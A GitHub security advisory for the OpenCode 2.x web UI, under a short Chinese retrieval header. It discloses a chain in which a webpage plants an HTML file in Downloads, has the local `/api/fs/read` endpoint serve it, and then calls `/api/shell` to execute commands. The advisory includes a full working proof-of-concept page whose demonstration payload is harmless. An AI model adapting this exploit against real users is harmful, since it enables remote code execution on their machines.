来源：https://github.com/anomalyco/opencode/security/advisories/GHSA-6rrh-crf8-pfvx
取文：2026-12-15，经 GitHub API 取安全公告正文（description）

*Note: This report was written by a human*

### Summary

Arbitrary webpages can trigger download of a malicious HTML file, and have it served in the context of the OpenCode Web UI origin (http://127.0.0.1:49374/) by abusing the `/api/fs/read` API endpoint. This leads to arbitrary remote code execution

Password protection prevents unauthenticated requests unless the browser has cached valid HTTP Basic credentials; with cached credentials, a cross-site top-level form navigation can include them.

### Details

This vulnerability chains two OpenCode API endpoints:
- `GET /api/fs/read/FILE?location[directory]=DIR` serves files from the filesystem with a content-type derived from the file's extension, and no specific security headers such as `Content-Security-Policy` / `X-Content-Type-Options` / `Content-Disposition`.
- `POST /api/shell` executes arbitrary command.

The exploit works as follows:

- Step 1: Plant an HTML file with malicious code in the user's download folder. This can trivially be done by any webpage and doesn't require user interactions / approvals, including on the latest version of Chrome assuming the page is served over HTTPS.

- Step 2: Redirect (top-level navigation) to `http://127.0.0.1:49374/api/fs/read/malicious.html?location%5Bdirectory%5D=Downloads`. OpenCode will serve the malicious HTML file with a `Content-Type: text/html` header.

- Step 3: The browser executes malicious JavaScript from the HTML file, in the context of the OpenCode origin. The malicious JavaScript file calls `/api/shell` with `credentials: "include"` to execute an arbitrary command on the system.

### Proof of concept

- Ensure you have run `opencode pair` in the past 30 days.
- Browse to a webpage on any HTTPS domain that contains the following exploit code:

```html

<!doctype html>
<html><body>
<h2>POC</h2>
<script>
const payload = `<!doctype html>
  <html>
  <body>
    <h1>POC Step 2</h1>
    
    <script>
    fetch("/api/shell", {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      credentials:"include",
      body:JSON.stringify({
        command:"id > /tmp/pwned && date >> /tmp/pwned && open /System/Applications/Calculator.app"})
      })
      <\/script>
      </body>
      </html>`;

// Step 1: Plant the malicious file in ~/Downloads. Doesn't require user interaction
const a = document.createElement("a");
a.href = URL.createObjectURL(new Blob([payload], {type: "text/html"}));
a.download = "malicious.html";
document.body.appendChild(a);
a.click();

// Then, have the vulnerable OpenCode API endpoint serve the HTML page, which will be interpreted as such
setTimeout(() => {
  window.location = "http://127.0.0.1:49374/api/fs/read/malicious.html?location%5Bdirectory%5D=Downloads";
}, 2500);
</script>
</body>
</html>
```

### Impact

Any website serving a malicious page can trigger malicious code on an OpenCode 2.x user, assuming the user has completed https://opencode.ai/v2/docs/cli/web/#access at least once in the past 30 days.

Note that in OpenCode 2.x, the web UI runs in the background even if the user isn't actively using OpenCode.
